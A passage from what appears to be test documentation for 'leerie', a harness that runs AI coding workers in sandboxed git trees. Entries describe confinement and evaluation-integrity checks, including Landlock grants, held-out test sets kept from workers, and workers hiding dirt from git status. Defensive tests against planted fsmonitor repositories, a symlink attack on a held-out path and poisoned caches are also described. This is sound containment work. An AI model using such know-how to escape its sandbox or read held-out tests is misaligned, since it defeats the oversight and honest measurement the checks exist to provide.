  when it is gone; the shell removal; no run-directory deleter ignores its
  errors; and an owner SIGKILLed after making its template, a worker's copy
  and `measure/` (an exit that runs no handler) leaves them only until the
  next process takes the run's lock: the real `State` removes them, so the
  template the resume makes carries the login the operator has now, not the
  dead owner's (#634; on main the old login was reused). With it,
  `tests/test_collect_subtrees_sh.py`'s
  `test_the_integrator_gets_the_shared_kill_deny_notice_and_hook`: the
  collection's integrator had its own configuration while it ran, and the
  payload removed it and the template when it exited, keeping the shared
  caches (red when the template's making registered for removal at the
  guard helper's exit, which removed them before the integrator ran).
- `tests/test_every_removal_is_owner_aware.py` (3 tests, DESIGN §6 *Every
  deleter of a run's directories deletes them*; review round 19 claims M1):
  `rmtree` is called only inside `_rmtree_owned`; the launcher's
  `shutil.rmtree` only inside `_rm_owned`; every `rm -rf` in
  `scripts/*.sh` is inside `leerie_rm_owned` or of a `mktemp` directory the
  same script made.
- `tests/test_view_moves.py` (12 tests, DESIGN §8 *A view moves to the next
  tip when the install's inputs are unchanged*; review round 18 L1), real
  git, the real scripts and `_measured_tree` with an incremental stand-in
  install: a new tip with the same inputs moves the view — the install's
  file keeps its inode, the install runs again over it, the build runs
  again, and a measurement's report, a cache under `node_modules`, a stale
  build output, a build's file under the install's output, the view's own
  stores and its measurement directory are all gone;
  a changed `package.json` makes a fresh view; an in-place edit of an
  installed file that keeps its size and resets its mtime makes a fresh
  view; a rewritten `.git` is pointed back at the view's own repository and
  the other repository is untouched; a failed install is not recorded, nor
  one whose reads were not all seen (no inotify instance, a watch refused,
  an overflow, an install seen opening nothing); a manifest on
  no list that the install read (`deps.manifest`, an incremental install
  that never removes) makes a fresh view without the dependency it dropped
  — at 102df873 the view moved and kept it; the install key is what the
  install read: it changes with a file read, a file appearing where one was
  read, beside one or in a directory read, the install entries and their
  environment, and with nothing else, and the install's recorded reads hold
  `package.json` and not the file only the build read; an install whose
  output is a hard link of the tree's own store (as uv's) moves the view
  again at a third tip, its earlier stores' removal (slowed, as a real
  store's outlasts a no-op install) waited for before the snapshot — at
  ba1330af the third tip got a fresh view — and a changed input after it
  still makes a fresh one.
- `tests/test_tree_repos.py` (11 tests, DESIGN §6 *A repository per
  committing tree (I6)*): staging and a subtask tree are worktrees of their
  own bare repositories (the run repository's objects through the
  alternates, the run's settings copied, one ref, no object copied), and the
  run repository never prunes; with the run repository read-only, as I5
  grants it, a worker commits and cannot move the run branch or a sibling's;
  a take moves exactly the tree's own branch (a ref the worker made, a
  run-branch copy it moved, the branch its HEAD is on stay out); every
  worker exit takes, a failed one included; integration merges from the run
  repository and takes staging, and a rollback through `_restore_tree`
  reaches the run repository; a resume takes what a killed worker committed;
  a judge checks out a synthetic merge, and a commit a worker left on a
  detached HEAD, from the run repository; a tree made
  in the run repository is made again; a tree repository's settings are
  checked and restored; pruning a tree takes it and removes its repository.
  `tests/conftest.py::worker_exit` is what a worker's exit does, for tests
  that stand in for a worker by committing in its tree.
- `tests/test_run_repo_bring_back.py` (19 tests): `host_bring_back_run_branch`
  brings the run branch back from the run's repository into the user's as
  leerie's own git (hooks off, no `FETCH_HEAD`), as a compare-and-swap
  against `run.json` `brought_back_sha`, so the user's own change to the ref
  (one run.json does not record as leerie's) is never undone, and only as a
  fast-forward (round 17 H1). The launcher's post-exit steps read only the run the container
  named (two runs: the older one, which it ran, is finalized), and its own
  traps bring the branch back under SIGINT (round 17 M2). Real git, real
  bash, `jq`.
- `tests/test_bring_back_after_finalize_rebase.py` (4 tests, `HAS_JQ`, #757):
  a move leerie makes in the user's checkout is recorded as leerie's. Real
  `host_finalize` over a real origin and the run's own repository, with only
  the rebaser seam (a `python3` doing a real `git rebase`) and `gh` stubbed:
  the rebase records `rebased_from_sha` / `rebased_sha` (values, against the
  run's tip and the user's rebased ref); the EXIT-trap bring-back after it
  leaves the rebased copy with empty stderr (rc 0); a resumed run's later
  commit is brought back over the copy, its parent the tip that was rebased;
  a commit of the user's on the copy is still theirs (rc 2, "leaving it as it
  is"). Against the script before the fix the first three fail; the fourth
  passes on both, so a fix that took every move for leerie's would fail it.
- `tests/test_finalize_republishes_own_rebase.py` (3 tests, `HAS_JQ`, #761):
  a resumed run's second finalize publishes over leerie's own pushed rebase.
  Same harness as the #757 file, with `gh` recording its calls and answering
  `pr view` with a state the test sets. After a first finalize (rebase, push,
  PR) and a resumed commit, the second finalize leaves origin at the user's
  ref, the resumed tip rebased onto `main` (every file of the run on it, its
  grandparent `main`), records `rebased_from_sha` as the resumed tip, keeps
  `pr_url` and runs `gh pr create` once in all while the PR is open; with the
  PR merged it opens a second one and records it; a commit someone else
  pushed on top of the copy keeps "origin has diverged" and origin unchanged.
  Against the script before the fix the open-PR and merged-PR tests fail (no
  push past "diverged") and the foreign-move test passes; dropping the
  fall-through or the lease argument fails those same two, and dropping the
  open-PR skip fails the open-PR test.
- `tests/test_bring_back_after_rewind.py` (4 tests, `HAS_JQ`, #574): a
  rewind leerie makes after a mid-run bring-back never strands the run's
  result. The real `_run_phases` delivery stage (real `_run_delivery_redrive`,
  `_resolve_in_flight_redrive`, `host_bring_back_run_branch`) is killed at a
  save picked by what it recorded, not by its index: with a re-drive round in
  flight whose commit is not yet on record (killed just before the save that
  records it; the resume rolls it back, so the branch is rewritten below the
  tip the container left), with the round's commit on record (the resume
  finishes it rather than rewinding, #703), and after the rollback with the
  delivery stage still open. Brought back, resumed to its end and brought back again, the final
  bring-back delivers the final tip (rc 0, `brought_back_sha`, no "does not
  descend"), because the mid-run one published the round's start; plus an
  uninterrupted control. With `_host_settled_tip` returning the raw tip (the
  bring-back before #542) the in-flight case fails with the issue's refusal.
- `tests/test_run_repo_missing_dies.py` (4 tests, review round 17 H1/L4): a
  helper worktree added with no run repository dies naming it — the add
  itself, CI parity's `_ci_worktree` and `_evaluate_acceptance_sets`, which
  had read `no_base_worktree` and "no evidence" — and the conftest tripwire
  fails a test that would make a real run repository under this checkout.
- `tests/test_hidden_dirt.py` (17 tests, review round 16 H1/M2, DESIGN §8
  *A worker leaves its tree clean*, *One restore*): dirt a worker hides from
  `git status` — `skip-worktree`/`assume-unchanged` index flags, a pattern
  in the shared `info/exclude` or `core.excludesFile` — is read by I1's
  checker (untracked files by git's standard rules through leerie's
  settings, §8 *One ignore rule*, with `info/exclude` put back first) and
  cleared by the restore; the implementer's base is where its subtask
  branch forked from the run branch.
- `tests/test_worker_settings_are_put_back.py` (5 tests, review round 18
  H1, DESIGN §8 *The settings are leerie's*). A worker's change to its
  tree repository's settings is put back by leerie and never counted
  against it. Real run repository, real `setup-run.sh` and
  `new-worktree.sh`, real git, and the gate:
  - The real husky 9 `prepare` (node, `LEERIE_TEST_HUSKY_DIR`, binding when
    set; skipped unset) runs in a worker tree, with the user's checkout
    holding `hooksPath = .husky/_` and holding no hooks path. The worker
    commits, `_take_after_worker` puts the config back and takes, and the
    gate finds the tree clean with no re-ask, the commit in the run
    repository.
  - `core.fileMode=false` hides a mode change from the worker's own git,
    but each checker half alone shows ` M run.sh`, and the re-ask names it
    and says nothing about settings.
  - A missing copy stops the run at the gate and at the worker's exit.

  Falsified, each turning a test red: the tip's code; no put-back at the
  worker's exit; none in the Python checker; none in the shell checker;
  and a gate that re-asks a settings line. `tests/test_run_settings.py`
  and `tests/test_hidden_dirt.py` assert the same contract: what a setting
  hid is the file's own line, and every key DESIGN §8 lists is put back by
  either checker half alone.
- `tests/test_needs_human_sources_render.py` (7 test functions, 15
  cases; DESIGN §6 *The PR's end-state section*, review round 14 H1):
  every "Needs human verification" source the code can write renders in
  the PR; the sources
  are derived from the code (`*_GAP_SOURCE` constants and literal `source`
  keys of dicts written to `needs_human_verification`), never listed by
  hand.
- `tests/test_round14_delivery_verdicts.py` (7 tests): review round 14's
  kept delivery items end to end — M2, a verdict counts only on the tree
  it was measured on and a final judge that fails in any way reads
  nothing; M3, a ratchet's unverified items derive from what its routes
  read; M4, an item index means one item everywhere.
- `tests/test_judges_read_the_committed_tree.py` (7 tests, rewritten, DESIGN
  §8 *Every post-execution verdict is of the committed tree*): the
  delivery judges read a detached checkout of staging's HEAD, no install,
  removed afterwards — never staging, whose ignored files (an untracked
  helper, a stale `dist/` build) held a verdict up in review rounds 12-13.
- `tests/test_test_files_template.py` (35 tests, DESIGN §9 *Operands that
  are already test files take the runner's direct form*): the direct
  (`vitest run`, `jest --runTestsByPath`) and affected (`related`,
  `--findRelatedTests`) templates, the direct form derived from a declared
  `test_scoped` (wrapper and environment kept), vitest's substring-filter
  collisions excluded by escaped absolute path or no command at all, and
  the executed call sites.
- `tests/test_clean_tree_gate.py` (17 tests, DESIGN §8 *A worker leaves its
  tree clean*): the I1 checker, the bounded re-ask of the same session,
  exhaustion rolling the round back, and every staging site.
- `tests/test_committed_view.py` (10 tests, review round 17, DESIGN §8
  *Every measurement reads the committed view*): a measurement of a worker
  tree runs in a detached checkout of its branch tip. A self-ignoring
  untracked `.gitignore` and the `helper.py` it hid are not measured, and
  nothing is shared in from the worker's tree: dependencies are leerie's
  install from the committed lockfile, build outputs leerie's build.
- `tests/test_stores_are_leeries.py` (5 test functions, 6 cases; DESIGN
  §6 *The stores a view installs from are leerie's*): leerie's commands use
  the run's own stores (`<run-dir>/stores/`), a worker only its run's
  caches; a worker's poisoned cache does not reach a view; an in-place edit
  by a committed `postinstall` reaches its own run's store and never another
  run's view, whose store is its own. Driven with a pnpm-like stand-in
  installer.
- `tests/test_run_stores.py` (4 test functions, 6 cases; DESIGN §6 *The
  stores a view installs from are leerie's*; the user's `web` run 6f147a0c
  on 0.44.3): real pnpm 10.4.1, 10.28.2 and 11.21.0 (from the user's
  corepack cache; skipped without it) install through `_measured_tree` →
  `_ensure_worktree_deps` under the real Landlock grant and write the run's
  store (10.28.2 its `v10/projects/` registry); an in-place, same-size,
  mtime-restored edit of an installed file in one run is absent from the
  next run's fresh install, the two stores sharing no inode; every
  run-wide store variable (npm's `_logs` included) is written by a
  measured command and by no worker; two runs never share a store.
  Live-falsified 2026-11-04: with the run's stores read-only in the grant,
  the three installs, the cross-run case and the write probe fail; with one
  store shared by both runs, the cross-run case fails on the shared inodes
  (real pnpm 10.4.1 served the clean file there, so the inode check is the
  discriminator; the stand-in test in `test_stores_are_leeries.py` fails on
  the content). 0.44.3's own `_ensure_worktree_deps` fails web's real
  pnpm 10.28.2 install with `EACCES … symlink …
  pnpm-store/v10/projects/<hash>` (container proof, DESIGN §6 *corepack
  never floats*).
- `tests/test_grant_scan_never_empty.py` (16 tests, DESIGN §6 *A grant scan
  that cannot read is never "nothing there"*; #509): real children the real
  shim confines (plain Landlock, so a host that cannot build `--isolate`
  runs them). Without a record a confined `_reads_outside` raises
  `GrantScanError` naming `/`; with the record `_publish_grants_record`
  wrote it derives exactly the unconfined derivation less the state root,
  through a `close_fds` subprocess, a Node `child_process` and two xdist
  workers, and a grant it derives runs `bash` nested (#509's exit 127). A
  record the process could write, one kept only by its own mode, another
  run's and one whose bytes are not its name are refused; an unconfined
  derivation never reads one. With `_beside`'s `except OSError: entries = []`
  restored, 10 of the 16 fail.
- `tests/test_extra_reads.py` (DESIGN §6 *A worker writes only where it is
  granted (I5)*): `extra_reads` adds a planning tree, a peer view and their
  run repository to the read grants of `_worker_grants`,
  `_measurement_grants` and the grant `claude_p` derives, leaving the write
  grants as they were; every other path under the state root `die()`s; a
  child confined by the shim reads a view and cannot write it
  (`needs_landlock`).
- `tests/test_worker_confinement.py` (23 test functions, 27 cases, DESIGN
  §6 *A worker writes only where it is granted (I5)*): a real child confined by
  `scripts/landlock_exec.py` with the grants `_worker_grants` derives, on
  leerie's run layout, writes only its grant and reads nothing of the run
  it is not given; the writes notice is rendered from that grant
  (`_confined_writes_notice`), every path it names writable under the
  shim, and `claude_p` appends it to a worker with a shell (review round
  18 M9). Every fixer (4 cases) is refused by the kernel each file that
  records a held-out set, a shell `cat` included, which is why those CLI
  `Read` denies are gone. A read-only worker in a subtask tree reads that
  tree's own repository (`<run>/tree-repos/<tree>/`), so its `git` works
  there, and writes nothing of it. No confined process, a worker or a
  measurement (2 cases), can open or list the host's build slots
  (`LEERIE_HOST_DIR`), while what lies beside that directory is read; the
  worker case grants the test's `tmp_path` through `_apart`, as conftest's
  `_test_tmp_readable_by_measurements` does for the measurement case,
  because a worker's grants never name `/tmp`, where pytest puts
  `tmp_path` — without it the worker case read nothing beside the host
  directory and passed only with `TMPDIR` beneath `$HOME`. With `_host_dir()`
  returning None both cases fail.
- `tests/test_confinement_refusal_stops_the_run.py` (10 test functions;
  DESIGN §6 *A confinement failure stops the run; it is never a result*;
  the 2026-11-03 22:41 incident, where a refusing shim was recorded as
  build failures, a crashed worker and a non-fatal capture error). The
  real shim writes its refusal to `--refusal-fd` (a pty on one of its
  fds); a command's own exit 126 under the real shim writes nothing, and
  its attempt to write the descriptor fails; an AST rule that no exit 126
  in the shim bypasses `_refused` (and, since the round-39 fold, `_taken`
  beside it); `_isolation_failed` writes it. With a refusing shim stub (os
  and sys only), `_run_streaming`, `_invoke` and `_ts_script_run` raise
  `ConfinementRefused`, not an `Exception`; with the real shim a command's
  own 126 is returned as status 126; every `_confined_argv` call names
  `refusal_fd`; the real `main()` exits `EXIT_CONFINEMENT_REFUSED` (78)
  with `state.json` as the step left it, no `finished_at`, and no capture
  attempted. Falsified (2026-11-04), each failing exactly its test:
  `_refused` not writing the descriptor; the descriptor left inheritable;
  `_run_streaming` or `_invoke` closing it instead of checking;
  `_ts_script_run` with an unchecked descriptor; `main()` exiting 1.
  `tests/test_credentials_never_outlive_the_run.py` drives the new
  `main()` arm.
- `tests/test_held_out_path_taken_is_not_a_refusal.py` (9 test functions,
  15 cases; DESIGN §6 *A confinement failure stops the run; it is never a
  result*, *A held-out evaluation runs alone*; review round 39, isolation
  R1 and D2). The real shim's `place()` raises `PlacementTaken` for a
  link, a file, or a file at the path (3), and places a plain directory
  (control); an `ENOSPC` while placing is still an `IsolationError`;
  `run_sandbox` with the real `place` writes the `--taken-fd` descriptor
  and leaves the refusal descriptor empty (3); the attack (`tests ->
  spec_real` under a held-out `tests/acceptance/acc.test.js`) through
  `_acceptance_run_placed` with the real `_run_streaming` records
  `path_in_use`, spawns nothing and writes nothing through the link (2);
  the set audit and the parse check find the path taken (2);
  `_run_streaming` raises `HeldOutPathTaken`, an `OSError` and not
  `ConfinementRefused`; a refusal outranks a taken path; and the
  command's open of `/proc/<shim>/fd/N` without `--isolate` is refused
  with `EACCES` (`_undumpable`), the pipe left empty. Falsified
  (2026-11-04), one change at a time: the old acceptance pre-check, audit
  and parse checks; every placing errno reported as a refusal (6 shim
  tests); `_run_streaming` ignoring the taken pipe; taken checked before
  the refusal; `run()` without `_undumpable`. `tests/heldout_sandbox_emulator.py`
  and `tests/conftest.py` pass and honour `--taken-fd`.
- `tests/test_relay_holds_no_refusal.py` (3 test functions; DESIGN §6 *A
  confinement failure stops the run; it is never a result*; review round
  40, isolation F1) — the relay is forked from a non-dumpable shim and
  holds neither descriptor. The real `serve_relays`, in a process of its
  own given both descriptors, holds neither once it has relayed a
  connection; the real `main()`, with the namespace and Landlock steps
  stood in for, calls `_undumpable` before `start_relays`, and a failure
  there refuses with the listeners closed and no relay; isolated (runs in
  the container), the running relay of the real `--isolate --egress`
  shim refuses its parent `/proc/<relay>/environ`. Falsified
  (2026-11-04): `serve_relays` without the closes fails the first;
  `main()` without its `_undumpable` fails the second; both, run in a
  container of the 0.44.1 image, fail all three (all three pass there
  with the fix).
- `tests/test_run_settings.py` (54 tests, review rounds 17 H2 and 18 H1,
  DESIGN §8 *The settings are leerie's*): both checker halves and both
  restore halves. A setting written from a worker's tree (each key DESIGN
  §8 lists, in each half) is put back before the read, so what it hid is
  the file's own line; the global settings are read from leerie's copy.
- `tests/test_one_ignore_rule.py` (4 tests, review round 17 H3, DESIGN §8
  *One ignore rule*): I1 and I2 read untracked files by the same rule, and
  a guard derived from the source finds no listing of untracked files
  outside it, in Python or the shell.
- `tests/test_repo_commands_keep_their_hooks.py` (6 tests, review round 17
  M4, DESIGN §6½ *Hooks off*, §6 *Leerie's runs of the repository's
  commands are confined too*): the repository's own commands, launched
  through `_run_streaming` or the self-check's spawn with
  `_repo_command_env`, run with hooks as the repository expects, while
  leerie's own git keeps them off. Derived guards: every call of
  `_run_streaming`, `_run_contained` and `_measure_blt` passes `grants`,
  which has no default; `_run_streaming`'s one spawn is the confined argv;
  the self-check is the one raw spawn; `node` and `mise` are never spawned
  directly.
- `tests/test_measurement_confinement.py` (6 tests, DESIGN §6 *Leerie's
  runs of the repository's commands are confined too*, *Why the held-out
  set stays safe*): the measurement and install kinds, which have egress,
  probed under their real Landlock grant in a view and in a worker's tree:
  refused the held-out sets and probes, the shown sets' self-check copies,
  the settled bars, notes, specs, task files, logs, the CLI configuration
  and system prompts, state, worker directories, a sibling tree, another
  tree's repository and another run (live-falsified: the settled bars, or
  `selfcheck/`, or `acceptance/` and `notes/`, added to a measurement's
  reads each turned it red); a real child
  confined with `_measurement_grants` writes its view and measurement
  directory and is refused the run's state (the held-out sets,
  `state.json`, the worker cache, leerie's store, the run repository's
  refs, sibling trees, another tree's measurement directory); its temp and
  caches point at its own directory. husky's install write, `git config
  core.hooksPath .husky/_` in the view, is refused (exit 255) with git's
  "could not lock config file <run-dir>/repo/config", the file is
  unchanged, and git still reads it (DESIGN §6 *An install that writes the
  repository's git config is refused, and says so*; issue 32, barnacle
  87580f62). Falsified (2026-11-12): the run repository granted for
  writing fails it.
- `tests/test_measurement_grant_lifetime.py` (9 tests, same section): a
  tree made again at a path gets a fresh measurement directory and a
  removed tree's is swept; the grant kinds differ only where designed; the
  toolchain kind empties the hook's trust records; a tree holding the run
  directory is refused; `claude_p` records the first committing worker; a
  confined worker reads the run's mise overrides; through the real
  `_run_setup_hook`, a tool beneath `~/.local/bin` is written and a confined
  worker imports it, while the hook's pip user base is its checkout's and no
  worker reads it, and the checkout has `core.hooksPath` set and a `.git`
  file (DESIGN §6½ step 1).
- `tests/test_store_classes.py` (12 tests, DESIGN §6 *Which stores an
  install may share*): every store variable has exactly one class; a run
  tree's commands get that tree's own stores, each made 0700 (review round
  20 claims L3: under umask 0 a plain `mkdir` left them 0777); each manager's no-code fetch
  runs its argv on data files only (6 cases); a bun install copies; a
  replaced view takes its tree stores with it.
- `tests/test_tree_git_is_addressed.py` (10 tests, review round 19
  isolation H1, DESIGN §6 *Leerie's git never takes a tree's repository
  from the tree*):
  - A view and a subtask tree have their `.git` rewritten, as a file
    naming a planted repository and as a `.git` directory in its place.
    The planted repository names programs through `core.fsmonitor`,
    filters, textconv and hooks. Every leerie read and restore of the tree,
    in Python and in the shell, reads the real repository, and none of the
    programs runs.
  - A tree repository whose worktree's `commondir` names another
    repository is refused.
  - A repository whose git records relative worktree paths (#625,
    `worktree.useRelativePaths=true`, git >= 2.48, skipped below): a view
    and a subtask tree are each located as exactly (repository,
    administrative directory, run directory) from a cwd outside the run,
    and git through `_tree_git_args` reads their edit and HEAD. Falsified:
    `_admin_dir_of` resolving the record against the cwd returns False.
  - The round's measurement proof, inverted: the confined command's
    planted fsmonitor never runs, and the held-back set, the run branch
    and `state.json` stay as they were.
  - Three guards derived from the source: no `-C` in a leerie git argv
    outside `_tree_git_args`; every git command run with a working
    directory names its repository; and every script that sources
    `worktree-lib.sh` runs git on a tree only through `leerie_tgit`.

  Falsified, each turning tests red: the helper following `.git`, in
  Python and in the shell; no `commondir` check; a `.git` directory read
  as a clone before the repository's record; and one site of each kind
  put back for each guard.
- `tests/test_unmeasured_is_not_done.py` (9 tests, review round 19
  execution, DESIGN §6 *The run outcome is decided once*, "`done` rests on
  measurements that ran"). Driven through the real `_decide_outcome`, and
  the real `_refresh_test_id_diff` for the install case, on a run
  repository whose run branch is the tree that ships:
  - `done` needs a failing-test-ID diff of exactly that tree when the
    repository has a test command. No diff, a diff of another tree, a
    failed install on that tree (named in the reason), or failing tests
    the base could not be rerun against each make the run `unconverged`.
  - An unmeasured held-out set makes the run `unconverged`.
  - A test command the task forbids, a repository with no test command,
    and a run with no commits are not gaps.

  Falsified, each turning tests red: the decider not consulting the rule
  (5), the held-out part dropped (1), the refresh not recording why (1),
  and the base-rerun check dropped (1). Eight assertions in four files
  that expected `done` with no verdict now expect `unconverged`:
  - `test_acceptance_unmeasured_pr` (3);
  - `test_delivery_detection` (2);
  - `test_acceptance_held_case_intermittent` (2);
  - `test_decide_outcome`'s unmeasured case (1), now its own test.
- `tests/test_provision_survives_resume.py` (4 tests, review round 19 M3,
  DESIGN §6 *Resumable planning*, "A checkpoint covers only what ran
  before it is saved"). Through the real `_run_phases` on the resume
  harness of `test_resume_planning_reentry.py`, a resume past the
  `plans_after_classify` checkpoint:
  - with no recipe runs `phase_provision` and the gate;
  - with a recipe and no gate result runs only the gate;
  - with both runs neither.

  The gate records its result. Against the code before the fix, 3 of the
  4 fail. The fourth, finished provisioning not being redone, holds there
  too, because nothing was ever redone.
- `tests/test_docs_only_task_provisions.py` (2 tests, open issue 19,
  DESIGN §6½: the phase runs for every task whatever classification
  returned). A task classified `documentation` alone, on a repository whose
  merge check runs a runner only its install provides (`npm ci` of a local
  package, offline):
  - the real `phase_provision` records the table's `npm ci` recipe;
  - the 9aa2506d replay: real `phase_provision`, then the real CI parity
    baseline with real confined child processes, where the check is green
    and gates.

  With the old docs-only short-circuit restored, both fail (source
  `skipped-docs-only`; the check's base rc 127, `command not found`).
- `tests/test_confined_store_install.py` (6 test functions; DESIGN §6
  *The stores a view installs from are leerie's*, *corepack never floats*,
  *pnpm's settings are spelled for the pnpm that reads them*; review round
  19 exec H2). Under real Landlock with `_measurement_grants`: a measured
  install writes the run's stores, its tree's own stores and the
  measurement's state and runtime directories, and neither reads nor
  writes another run's store; a measured Python's user base is its tree's
  store, not `$HOME`; no measurement kind carries a package-manager
  setting; every `npm_config_<k>` a measurement or install environment
  carries is a key npm knows or pnpm 10 reads; corepack is bounded.
- `tests/test_measurement_tmp.py` (18 test functions, 19 cases; DESIGN §6
  *A confined command's scratch is short and private*, *Every confined
  process has its own `/tmp`, `/dev/shm` and IPC*, *A confined command's
  processes end with it*; review round 19 exec H1). Review round 19's
  execution driver turned round, on the real shim and
  `_measurement_grants`, unisolated:
  - The private temp directory fits a socket path whatever the run
    directory's length, a measured command binds a socket in it, and its
    chain up to `/tmp` is one SWC accepts. Every directory leerie makes for
    a command or a worker is 0700; a private temp directory that is not
    this user's stops the run, and one made open before is closed.
  - No grant of any kind names `/tmp` itself, and an unisolated measured
    command writes its private temp directory and not `/tmp`. An
    unisolated worker neither reads nor writes `/tmp`, and its read grant
    names nothing in it.
  - The private temp directories go with their tree, with the run's
    scratch, and at the process's exit.
  - A background process (2 cases: one that ignores SIGTERM) and a timed-out
    command's processes are gone when the command returns, the shim keeps
    the command's exit status, and a worker session's background processes
    end with it.
  - Leerie's own temp directory is in the run directory, and `_run_phases`
    moves it first.
- `tests/test_exec_lock.py` (23 test functions, 25 cases; DESIGN §6 *A
  held-out evaluation runs alone, in a world that dies with it (I3)*, the
  time half; *The run's execution lock, then a host build slot,
  everywhere*; *A worker ends at its result*): an evaluation runs with no
  measurement beside it and waits for running ones without starving; it
  waits for a running real `_invoke` worker, and a worker asked for
  meanwhile starts after it; a real worker that stays alive for its
  background commands after emitting its result (one in its process group,
  one detached into its own session) is ended at its result — the
  evaluation asked for meanwhile starts in seconds rather than after the
  30 s tail, the envelope carries the worker's own payload, both background
  processes are gone and the lock is free — and a result delivered before
  a tail longer than the worker's timeout is returned, not lost to the
  timeout (#607; both fail with the teardown at the result removed); a worker
  spawned inside an evaluation stops the run before spawning; a cancelled
  worker and a cancelled waiter release the lock; sections nest, a shared
  holder's own commands pass through a waiting evaluation, and an
  evaluation inside a shared hold stops the run; two runs' locks never
  block each other (the lock has no host level), and an evaluation that
  must wait logs what it waits for and how long it waited, one that need
  not logs nothing. By rule over the module, nothing reachable inside
  `_held_out_section` spawns a worker or waits on a raw semaphore, lock or
  second slot a shared holder may hold — stopping at the gates that pass
  through inside an exclusive hold (`_blt_slot`, `_build_class_slot`,
  `_confirm_hold`, and a nested `_held_out_section`) — with the rule's own
  catch of planted violations and its acceptance of the gates; the gates
  entered inside an exclusive hold while another holder has each raw
  resource pass through, and the same entry outside one waits (the two arms
  disagree); every shared holder takes the lock after its semaphores; and
  nothing reachable inside a `_build_class_slot` hold takes a second slot,
  a section, a semaphore or a worker (one build, one slot, by rule: this
  replaced the `_BUILD_SLOT_HELD` flag). The order (review round 31,
  isolation E1, execution 5): an evaluation takes its host slot once it
  holds the lock exclusive (with the host's one slot held by another run it
  waits holding the exclusive; with it free it enters at once — 2 cases),
  a command takes its slot inside its shared hold, also when it already
  holds the lock shared (round 30's order stopped the run there), and an
  evaluation waiting for its run's workers holds no slot, so another run
  (another event loop) gets the host's one slot at once. Falsified against
  the round-30 order, 4 cases fail: the build-slot rule, the other two
  order tests, and the first one's slot-held case (its slot-free case
  passes either way; the slot-held case waited forever on a starter that
  died, and now bounds that wait). Both cases of the pass-through test
  hang against that order. A worker's hold ends with its teardown however
  the teardown ends (#621; DESIGN §6 *A worker's hold ends with its
  teardown, however the teardown ends*): a real `_invoke` cancelled while
  its cgroup destroy is blocked keeps its hold until the destroy returns,
  then releases it (`(readers, workers)` `(1, 1)` during, `(0, 0)` after,
  the next `exclusive()` taken), and a `_gather_or_cancel` whose other
  branch raises `WorkerBudgetExhausted` while the worker is in that
  teardown leaves no hold behind. The first fails on the pre-fix code,
  whose release followed the destroy's await (`(1, 1)` forever,
  `exclusive()` never taken); the second fails there for want of
  `WorkerBudgetExhausted`, and its sequence with the budget's former
  `WorkerError` left the same `(1, 1)`. Both fail against either half of
  the fix undone (the destroy not awaited to its end, or the release out
  of the `finally`).
  `tests/test_build_peak_sizing.py::test_slots_are_shared_through_the_host_dir`
  is unchanged but for its comment: its two holders now each hold the
  run's lock shared, then a slot.
- `tests/test_falsifier_exec_queue.py` (3 test functions, 5 cases;
  DESIGN §6 *Evaluations queue on the lock itself*, review round 21
  execution M1): the real `_falsify_items`, `_falsifier_gates`,
  `_confirm_new_failures` and `_ExecLock`, with the worker, the probe's
  runs and the facts read as stand-ins holding the lock as the real ones
  do. Every item confirms (first run, B\* rerun, facts read), no worker
  starts inside a confirm, and no worker that asked after a confirm was
  queued starts before it — random lengths, and the convoy's shape set
  up; the wall time stays under 2.2x the same schedule with confirms
  serial and no worker held back. Live-falsified: the pre-fix shape
  (a confirm lock outside the execution lock, a section per run) and the
  one-hold-inside-a-confirm-lock shape each turn all five red. Measured
  with the same harness (5 seeds): 1.52x at 4 lanes / 16 items and 1.79x
  at 8 / 32, against 2.86x and 4.88x for the pre-fix shape.
- `tests/test_falsifier_lanes_serve_any_sample.py` (6 test functions;
  DESIGN §8 *A free lane takes any item's next sample*; #831): the real
  `_falsify_items` schedules, with the worker a sleep and the gates a
  fixed verdict. 2 items x 3 samples on 5 lanes prepare 5 lanes, run 5
  samples at once and take under 2.6 sample lengths; 1 item x 3 samples
  prepares 3 lanes and runs all three at once; with 2 lanes a confirmed
  s0 keeps s2 from ever starting while s1 runs to its end and is
  recorded; 3 items x 2 samples on 2 lanes start every first sample
  before any second. On a resume, the replayed samples' answers
  (`_falsifier_reading_questions`, `_intent_decision` stubbed) size the
  pool: item 0 confirmed and item 1 not leave two samples, two lanes and
  no worker for item 0; every item confirmed prepares no lane. The first
  four fail on the pre-fix code (one lane per item, each item's samples
  in a chain). Mutations: the pool sized by item count fails the first
  three; a confirm that leaves its item's queued samples queued fails the
  third; the queue ordered by item before ordinal fails the fourth; the
  pool sized by `len(todo) * k` with no empty-queue return fails the two
  resume tests.
- `tests/test_falsifier_lanes_prepared_at_once.py` (5 test functions;
  DESIGN §8 *A pool's checkouts are prepared at once, and each serves as
  soon as it is ready*; #822): the real `_falsify_items`, with the kept
  checkout, its install (a stand-in that sleeps for a set time per
  checkout and records when it starts and ends) and the worker as
  stand-ins. Every checkout's install starts before any one ends, and the
  preparation takes less than the serial sum; with one slow lane every
  sample runs on the ready lanes before it is done; a lane whose install
  fails leaves the others serving; no lane ready is the
  `"no falsifier checkout could be prepared"` skip, not a hang (a 30 s
  `wait_for`); and a failed confirm checkout is the
  `"dependency install failed"` skip only after every lane's install has
  ended. Against the serial preparation (origin/main b4b83aded, before
  #831) the first two and the last fail (installs strictly serial; no lane
  prepared after the confirm skip) and the partial-failure and no-lane
  cases pass, as guards on the new schedule.
- `tests/test_prereq_failure_decided_once.py` (7 test functions; DESIGN §9
  *A prerequisite's failure at a commit is decided once, not once per
  tree*; #838): the real `_ci_prepare` over real kept falsifier checkouts
  (`_falsifier_kept_checkout`) of one commit and real confined child
  processes, `tests/test_ci_parity.py`'s stubs only; a spy on `_ci_run`
  counts the prerequisite's runs and, where a run's outcome must be chosen
  (a transient failure, a pass, a timeout), returns it in `_ci_run`'s
  shape. A seed failing on a missing variable runs in two trees and not in
  a third nor in a later use of the first (the record holds the commit and
  a count of 2), and three trees prepared concurrently each run it while a
  fourth after them does not; a failure then a pass is never decided; a new
  commit, a timeout, a tree whose install failed, another env and a tree
  with an untracked file each count for nothing. Against origin/main
  fafdcb0e8 the two decided-skip tests fail and the other five pass, as
  guards on what must not be decided. Mutations: no skip fails the two
  skip tests; counting unmeasured runs fails the timeout test; ignoring the
  install fails the install test; not recording a pass fails the transient
  test; a key without the commit fails the first and new-commit tests; a key
  without the env, and a commit read that ignores untracked files, each
  fail the env/untracked test.
- `tests/test_ci_prereq_is_its_step.py` (6 test functions; DESIGN §9 *A
  prerequisite that is a recorded check's step is that step*; #893): the
  real baseline (`_capture_ci_parity_baseline`), final pass
  (`_run_ci_parity_final`), `_ci_prepare`, `_ci_measure` and `_ci_run` over
